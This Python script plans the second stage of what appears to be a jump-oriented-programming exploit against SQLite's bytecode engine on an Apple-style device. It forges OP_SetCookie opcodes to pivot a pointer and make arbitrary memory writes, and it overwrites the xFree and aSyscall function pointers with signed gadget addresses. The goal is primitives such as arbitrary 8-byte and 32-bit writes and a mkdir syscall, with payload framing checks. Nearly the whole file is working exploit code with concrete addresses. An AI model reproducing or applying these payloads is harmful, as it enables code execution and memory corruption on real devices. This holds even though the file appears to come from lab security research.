#!/usr/bin/env python3
"""plan_stage2.py - concrete "JOP step 2" program plan for ONE VACUUM (lab check of the
payload framing only; no device run).

Model (lab-measured, scripts/exp_far_p2.py): with aData pivoted once (op0, P2=301 ->
low32(X-36)), each following OP_SetCookie P1=2 P2=k writes bswap32(P3) (put4byte,
big-endian) at X + 4*k, k signed 32-bit -> 1 pivot + N independent 4-byte writes at
arbitrary addresses within +-8 GiB of X (same high32).

Two payload mounts (agents/fce5-aop, agents/arb-write):
  * static  (gen_pw / exploit-gen gen_stage2): program starts at slot 0; 21 slots
    (slots 0..17 then Goto(18) -> slots 18,19,20): up to 19 SetCookie + Halt.
  * dynamic (gen_dyn_fce5, trigger): slots 0..7 = Goto(8), program starts at slot 8:
    slots 8..17 + Goto(18) + slots 18..20 -> 12 opcodes max (11 SetCookie + Halt).

Static stage-2 values (slide S known from backup 1; signed pointer words read at runtime
by dyn-read) are shown with S = 0; every address below is "dsc offset + S".

Run: python3 plan_stage2.py
"""
import os
import sys

REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", ".."))
sys.path.insert(0, os.path.join(REPO, "agents", "fce5-aop"))
import mkprog  # noqa: E402

X = 0x1eba99000          # anchor (inside the unreferenced __DATA.__bss gap)
A0 = 0x1eba98800         # fake unixFile struct (zero area; A0..A0+0xc0 wiped by unixClose)
G_WORD = 0x802000001e913078   # slot 0x1e4154af8 -> G = 0x19e913078
T_WORD = 0x801000001e7eb618   # slot 0x1e4153eb0 -> unixClose-like 0x19e7eb618 (carried in p, not a write)
F_WRITE8_WORD = 0x801000001e803ff8   # slot 0x1e4153a68 -> thunk 0x19e803ff8: *(u64*)x1 = *(u64*)(x0+8)
F_MKDIR_WORD = 0x80200000bfd89438    # slot 0x1ef3aac58 (aSyscall mkdir pCurrent) -> _mkdir
F_WR32_WORD = 0x801000001e8c9fe4     # slot 0x1e41547d0 -> 0x19e8c9fe4: *(u32*)(x0+0x1e8) = w1


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, "big"), "little")


def dw(addr):
    d = addr - X
    assert d % 4 == 0, hex(addr)
    k = d // 4
    assert -2**31 <= k < 2**31, hex(addr)
    return k


def pairs(addr, v64):
    return [(addr, v64 & 0xffffffff), (addr + 4, (v64 >> 32) & 0xffffffff)]


def common(fword):
    w = []
    w += pairs(0x1edec2218, G_WORD)        # xFree <- G
    w += pairs(0x1ef3aacd0, fword)         # aSyscall.munmap pCurrent <- F
    return w


def build(label, writes, trampoline_ok=True):
    ops = [mkprog.op("SetCookie", p1=2, p2=301, p3=bswap32(X - 36))]
    for addr, val in writes:
        ops.append(mkprog.op("SetCookie", p1=2, p2=dw(addr), p3=bswap32(val)))
    ops.append(mkprog.op("Halt"))
    pay = mkprog.make_payload(ops)
    ok, est, out = mkprog.check_framing(pay)
    n = len(ops) - 1
    print("== %s" % label)
    print("   %d SetCookie + pivot + Halt = %d opcodes : static (<=20) %s ; trampoline (<=12) %s"
          % (n, len(ops), "OK" if len(ops) <= 20 else "TOO BIG", "OK" if len(ops) <= 12 else "too big"))
    for addr, val in writes:
        print("      P2=%9d  [0x%x] <- 0x%08x" % (dw(addr), addr, val))
    print("   framing ok=%s" % ok)
    if not ok:
        for i in range(min(len(pay), len(out))):
            if pay[i] != out[i]:
                print("   FRAMING MISMATCH at payload offset %d: pay=%02x out=%02x" % (i, pay[i], out[i]))
                break
    return ok


def plan_write8(label, explicit_zeros):
    """F = thunk 0x19e803ff8: arg0 = S_val (A0+0x100), arg1 = D -> *(u64*)D = V."""
    S_val = A0 + 0x100
    V = 0x1122334455667788
    D = 0x1edec5af8
    w = common(F_WRITE8_WORD)
    if explicit_zeros:
        w += [(A0 + 0x10, 0), (A0 + 0x30, 0), (A0 + 0xa0, 0)]
        w += [(A0 + 0x18, 0xffffffff)]
    else:
        # minimal: +0x10/+0x18/+0x30/+0xa0 left to the zero BSS; A0+0x18=0 => T calls close(0)
        pass
    w += pairs(A0 + 0x68, S_val) + pairs(A0 + 0x58, D) + pairs(S_val + 8, V)
    return build(label + (" (zeros ecrits)" if explicit_zeros else " (BSS deja a zero, sans -1)"), w)


def plan_write8_ptr(label):
    """F = thunk 0x19e803ff8 with arg0 = slot-8: copies the signed pointer of slot 0x1e4154af8
    (G) to D (value not written by the program; no scratch value needed)."""
    D = 0x1ef3aacd0          # e.g. re-copy into another slot
    w = common(F_WRITE8_WORD)
    w += [(A0 + 0x18, 0xffffffff)]
    w += pairs(A0 + 0x68, 0x1e4154af8 - 8) + pairs(A0 + 0x58, D)
    return build(label, w)


def plan_mkdir(label):
    path = b"/tmp/nb_jop_x\x00".ljust(16, b"\x00")
    P = A0 + 0xc0
    w = common(F_MKDIR_WORD)
    w += [(A0 + 0x18, 0xffffffff)]
    w += pairs(A0 + 0x68, P) + [(A0 + 0x58, 0x0ff), (A0 + 0x5c, 0)]
    for i in range(0, 16, 4):
        w.append((P + i, int.from_bytes(path[i:i + 4], "little")))
    return build(label, w)


def plan_mkdir_min(label):
    """trampoline-sized mkdir: path "/tmp/nb\0" (8 bytes), mode low dword only, no -1."""
    path = b"/tmp/nb\x00".ljust(8, b"\x00")
    P = A0 + 0xc0
    w = common(F_MKDIR_WORD)
    w += pairs(A0 + 0x68, P) + [(A0 + 0x58, 0x0ff)]
    for i in range(0, 8, 4):
        w.append((P + i, int.from_bytes(path[i:i + 4], "little")))
    return build(label, w)


def plan_wr32(label):
    D = 0x1edec5af8
    w = common(F_WR32_WORD)
    w += [(A0 + 0x18, 0xffffffff)]
    w += pairs(A0 + 0x68, D - 0x1e8) + [(A0 + 0x58, 0xdeadbeef), (A0 + 0x5c, 0)]
    return build(label, w)


if __name__ == "__main__":
    oks = [
        plan_write8("A1) write-8 (F=0x19e803ff8) : *(u64*)D = V", True),
        plan_write8("A2) write-8 (variante minimale trampoline)", False),
        plan_write8_ptr("A3) copie d'un pointeur signe (F=0x19e803ff8, arg0=slot-8)"),
        plan_mkdir("B) syscall mkdir(path, 0377) (F=aSyscall.mkdir ; zero BSS)"),
        plan_mkdir_min("B2) mkdir variante minimale trampoline"),
        plan_wr32("C) write-32 (F=0x19e8c9fe4) : *(u32*)(arg0+0x1e8) = arg1"),
    ]
    print("ALL FRAMING OK" if all(oks) else "SOME FRAMING FAILED")
